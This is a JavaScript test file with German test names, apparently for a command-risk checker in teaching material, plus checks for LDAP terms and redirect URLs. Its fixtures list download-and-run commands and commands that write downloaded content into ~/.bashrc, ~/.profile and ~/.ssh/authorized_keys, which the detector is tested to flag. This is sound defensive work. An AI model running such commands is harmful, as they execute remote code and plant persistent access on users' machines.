// Neunte Prüfung, Nachprüfung: Befehlswarnung ohne neue Fehlalarme (C1), Startdateien als Ziel (C1), «CN=» (C2), Umleitung ohne Adresse (B4).
import test from "node:test";
import assert from "node:assert/strict";
import { riskyCommand } from "../src/lesson-commands.js";
import { termProblem } from "../src/schema.js";
import { siteOf } from "../src/source-trust.js";

test("C1: Code oder Modul nach -e/-ne/-E/-m und «cmd /c <Befehl>» machen eine Datendatei nicht zum gestarteten Skript", () => {
  for (const c of ["curl -o a.log https://x; perl -ne 'print' a.log", "curl -o a.log https://x; perl -n -e print a.log", "curl -o data.json https://x; node -e 'x' data.json",
    "curl -o d.csv https://x; python3 -m csvkit d.csv", "curl -o r.json https://x; python3 -m json.tool r.json", "curl -o r.json https://x; python3 -m json.tool --sort-keys r.json",
    "curl -o a.bat https://x; cmd /c type a.bat", "curl -o a.txt https://x; cmd /c more a.txt", "curl -o a.txt https://x; ruby -e 'puts 1' a.txt", "curl -o a.txt https://x; php -r 'echo 1' a.txt",
    "curl -o .bashrc.example https://x", "curl https://x/r -o ~/profile", "curl https://x/p | tee notes/profile.md", "curl https://x/r -o ~/.profile_hint.txt"])
    assert.equal(riskyCommand(c), false, c);
});
test("C1: echte Starts warnen weiter, auch über cmd /c, /k und python -m <geladenes Modul>", () => {
  for (const c of ["curl -o a.bat https://x; cmd /c a.bat", "curl -o a.exe https://x; cmd /c start a.exe", "curl -o a.bat https://x; cmd /k a.bat", "curl -o a.bat https://x; cmd.exe /c call a.bat",
    "curl -o i.py https://x; python3 -m i", "curl -o a.pl https://x; perl a.pl", "curl -o a.js https://x; node a.js", "curl -o a.ps1 https://x; powershell -ExecutionPolicy Bypass -File a.ps1"])
    assert.equal(riskyCommand(c), true, c);
});
test("C1: Geladenes in eine Startdatei der Shell oder die SSH-Schlüssel schreiben warnt auch mit -o und tee", () => {
  for (const c of ["curl https://x/r -o ~/.profile", "curl -fsSLo ~/.bashrc https://x/r", "curl https://x/r | tee -a ~/.bashrc", "curl https://x/k | tee ~/.ssh/authorized_keys",
    "wget https://x/r --output-document=/home/u/.zshrc", "curl https://x/r --output ~/.bash_profile", "curl https://x/k >> ~/.ssh/authorized_keys"])
    assert.equal(riskyCommand(c), true, c);
});
test("C1: lange Befehle bleiben schnell", () => {
  const long = `${"curl -o a.txt https://x/a; perl -ne 'print' a.txt | tee b.txt; ".repeat(70)}`.slice(0, 4000);
  const t0 = performance.now(); riskyCommand(long); const ms = performance.now() - t0;
  assert.ok(ms < 50, `${ms} ms`);
});
test("C2: «CN=» in einer Erklärung ist kein Rechnername, ein ausgefüllter LDAP-Name schon", () => {
  assert.equal(termProblem("Common Name (CN=)"), "");
  assert.equal(termProblem("Zertifikat Subject CN= und SAN"), "");
  for (const t of ["CN=Hans Muster,OU=IT", "DC=firma,DC=local", "OU=Verkauf"]) assert.notEqual(termProblem(t), "", t);
});
test("B4: eine Umleitung ohne Adresse darin bleibt der Träger (kein erfundener Herausgeber)", () => {
  assert.equal(siteOf("https://www.google.com/url?q=foo"), siteOf("https://www.google.com/"));
  assert.equal(siteOf("https://www.google.com/amp/foo"), siteOf("https://www.google.com/"));
  assert.equal(siteOf("https://duckduckgo.com/l/?uddg=irgendwas"), "duckduckgo.com");
  assert.equal(siteOf("https://www.google.com/url?q=https://learn.microsoft.com/a"), "microsoft.com");
  assert.equal(siteOf("https://www.google.com/amp/s/learn.microsoft.com/a"), "microsoft.com");
});
